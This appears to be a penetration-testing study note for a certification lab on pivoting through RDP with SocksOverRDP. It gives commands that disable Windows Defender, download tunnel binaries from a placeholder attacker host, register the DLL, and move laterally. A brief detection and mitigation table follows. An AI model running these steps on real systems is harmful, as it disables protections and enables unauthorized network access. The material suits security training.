---
tags:
  - cpts
  - penetration-testing
  - socks-tunneling
date: "2023-10-16"
status: complete
difficulty: intermediate

# RDP and SOCKS Tunneling with SocksOverRDP

> **🎯 Objective:** Understand how to use SocksOverRDP for pivoting in Windows environments.

---

## 📋 Overview

SOCKS tunneling through RDP Dynamic Virtual Channels (DVC) is a technique that leverages the built-in capabilities of Remote Desktop Protocol (RDP) to establish covert tunnels. This method uses the `SocksOverRDP` tool, which includes a client-side DLL and server-side executable for Windows pivoting.

**Key Concepts:**
- RDP Dynamic Virtual Channels
- SOCKS tunneling
- Network pivoting

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
nmap -sV -Pn <target_ip>
```

### Service-Specific Enumeration
```bash
xfreerdp /v:<target_ip> /u:<username> /p:<password>
```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| Windows Defender disabled | Increased risk of lateral movement | High |
| RDP service enabled | Potential for unauthorized access | Medium |

### Misconfiguration Checklist
- [ ] RDP service is enabled and accessible from untrusted networks.
- [ ] Default credentials are in use on the target system.
- [ ] Windows Defender is not fully disabled.

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: Disable Windows Defender
```powershell
Set-MpPreference -DisableRealtimeMonitoring $true
```

### Attack Vector 2: Transfer SocksOverRDP Components
```powershell
Invoke-WebRequest -Uri "http://<attacker_ip>:8000/SocksOverRDP-Plugin.dll" -OutFile "SocksOverRDP-Plugin.dll"
Invoke-WebRequest -Uri "http://<attacker_ip>:8000/SocksOverRDP-Server.exe" -OutFile "SocksOverRDP-Server.exe"
```

### Attack Vector 3: Establish RDP Tunnel
```bash
xfreerdp /v:<target_ip> /u:<username> /p:<password>
regsvr32.exe SocksOverRDP-Plugin.dll
.\SocksOverRDP-Server.exe
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```powershell
whoami /priv
Get-Process -IncludeUserName | Where-Object { $_.UserName -like "*SYSTEM*" }
```

### Persistence & Lateral Movement
```bash
mstsc.exe /v:<next_target_ip>
```

---

## 🗺️ Exam Mental Model

```
[Attack Host] → [RDP Session] → [Internal Target] → [Final Destination]
   xfreerdp     SocksOverRDP      DVC Tunnel        Target Service
   Proxifier    Plugin.dll        Server.exe        172.16.6.155
```

> [!SUCCESS] RDP Pivoting Rule of Thumb
> Use SocksOverRDP when SSH is blocked and Windows-only pivoting is required.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| Disable Windows Defender | Check event logs for policy changes | Enable real-time protection |
| Transfer files via RDP | Monitor file transfers in RDP sessions | Use file integrity monitoring |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. SocksOverRDP uses Dynamic Virtual Channels to tunnel traffic over RDP.
> 2. Disable Windows Defender and transfer necessary files via RDP or HTTP download.
> 3. Establish a SOCKS proxy through Proxifier for pivoting.

---

## 🔗 Related Topics

- [[Windows Pivoting]]
- [[SOCKS Tunneling]]
- [[RDP Security]]

---

## 🧪 Practice

- [ ] HTB Room: RDP-Pivot
- [ ] CTF Challenge: Windows Network Pivot
- [ ] Reproduce exploit manually without tools